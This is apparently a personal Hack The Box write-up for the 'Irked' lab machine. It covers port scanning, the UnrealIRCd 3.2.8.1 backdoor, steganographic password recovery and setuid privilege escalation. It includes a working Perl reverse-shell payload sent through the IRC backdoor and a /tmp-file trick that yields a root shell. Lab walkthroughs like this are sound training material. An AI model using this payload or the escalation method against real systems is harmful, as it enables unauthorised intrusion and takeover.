# HTB Irked


IP: 10.129.154.126

nmap:

```
PORT      STATE SERVICE REASON         VERSION
22/tcp    open  ssh     syn-ack ttl 63 OpenSSH 6.7p1 Debian 5+deb8u4 (protocol 2.0)
| ssh-hostkey: 
|   1024 6a:5d:f5:bd:cf:83:78:b6:75:31:9b:dc:79:c5:fd:ad (DSA)
|   2048 75:2e:66:bf:b9:3c:cc:f7:7e:84:8a:8b:f0:81:02:33 (RSA)
|   256 c8:a3:a2:5e:34:9a:c4:9b:90:53:f7:50:bf:ea:25:3b (ECDSA)
|_  256 8d:1b:43:c7:d0:1a:4c:05:cf:82:ed:c1:01:63:a2:0c (ED25519)
80/tcp    open  http    syn-ack ttl 63 Apache httpd 2.4.10 ((Debian))
|_http-server-header: Apache/2.4.10 (Debian)
|_http-title: Site doesn't have a title (text/html).
111/tcp   open  rpcbind syn-ack ttl 63 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100024  1          33051/udp   status
|   100024  1          39119/tcp   status
|   100024  1          56108/tcp6  status
|_  100024  1          59229/udp6  status
6697/tcp  open  irc     syn-ack ttl 63 UnrealIRCd
8067/tcp  open  irc     syn-ack ttl 63 UnrealIRCd
39119/tcp open  status  syn-ack ttl 63 1 (RPC #100024)
65534/tcp open  irc     syn-ack ttl 63 UnrealIRCd
Service Info: Host: irked.htb; OS: Linux; CPE: cpe:/o:linux:linux_kernel
```


## Website

![](<images/Pasted image 20261220140742.png>)


web is fairly simple and static and it points us towards the IRC ports so we gotta do some digging and reading to see how we can take advantage of this

reading through documentations and videos about IRC we can succefully connect the IRC port and extract some banners for information

![](<images/Pasted image 20261220143407.png>)

Unreal3.2.8.1 has a very old backdoor RCE that is very simple to exploit, doing some research we can find that we can once a user is created in the irc channel we can invoke AB; and incert any perl command we want, from that we can use msfvenom or websites like revshell to create our payload, I used msfvenom but revshells works just as fine

```perl
AB;perl -MIO -e '$p=fork;exit,if($p);foreach my $key(keys %ENV){if($ENV{$key}=~/(.*)/){$ENV{$key}=$1;}}$c=new IO::Socket::INET(PeerAddr,"10.10.17.137:9001");STDIN->fdopen($c,r);$~->fdopen($c,w);while(<>){if($_=~ /(.*)/){system $1;}};
```

after running that payload we will get a shell as the ircd user and we can move to enumerating for the next target and privesc

![](<images/Pasted image 20261220144838.png>)

 doing some poking around and grepping for passwords we can find the following file that we can actually read inside the other users home directiroy

![](<images/Pasted image 20261220145756.png>)

UPupDOWNdownLRlrBAbaSSss

reading it alone and if you are a gamer you will get the reference to the konami code :)

now the .backup file is pointing us to steganography and the only images that we have seen so far through out this box is the image on the website, we can pull it and use steghide to extract the hiddent text using the passphrase we got from the ircd user

```bash
steghide extract -sf irked.jpg -p UPupDOWNdownLRlrBAbaSSss
```

![](<images/Pasted image 20261220150543.png>)

from the pass.txt we see that we get the following password

Kab6h+m+bbp2J:HG

![](<images/Pasted image 20261220150642.png>)

 we can use it and see that we get djmardov's password


## Privesc

no sudo we can see if root is running any binaries
 running linpeas we can see that there are a few binaries with setuid permission on that we can leverage that I think are not default to linux I tried to match it with my own binaries in my vm and the one that stands out the most is the following one

![](<images/Pasted image 20261220152448.png>)


we can try running it and see what happens

![](<images/Pasted image 20261220152528.png>)

the error is exactly what we want, its looking for a file in /tmp that doesnt exist. and in theory we should just be able to make that file and just have it invoke /bin/bash and it should drop us into a root shell![](<images/Pasted image 20261220152910.png>)

and it did and we can grab root.txt

![](<images/Pasted image 20261220153327.png>)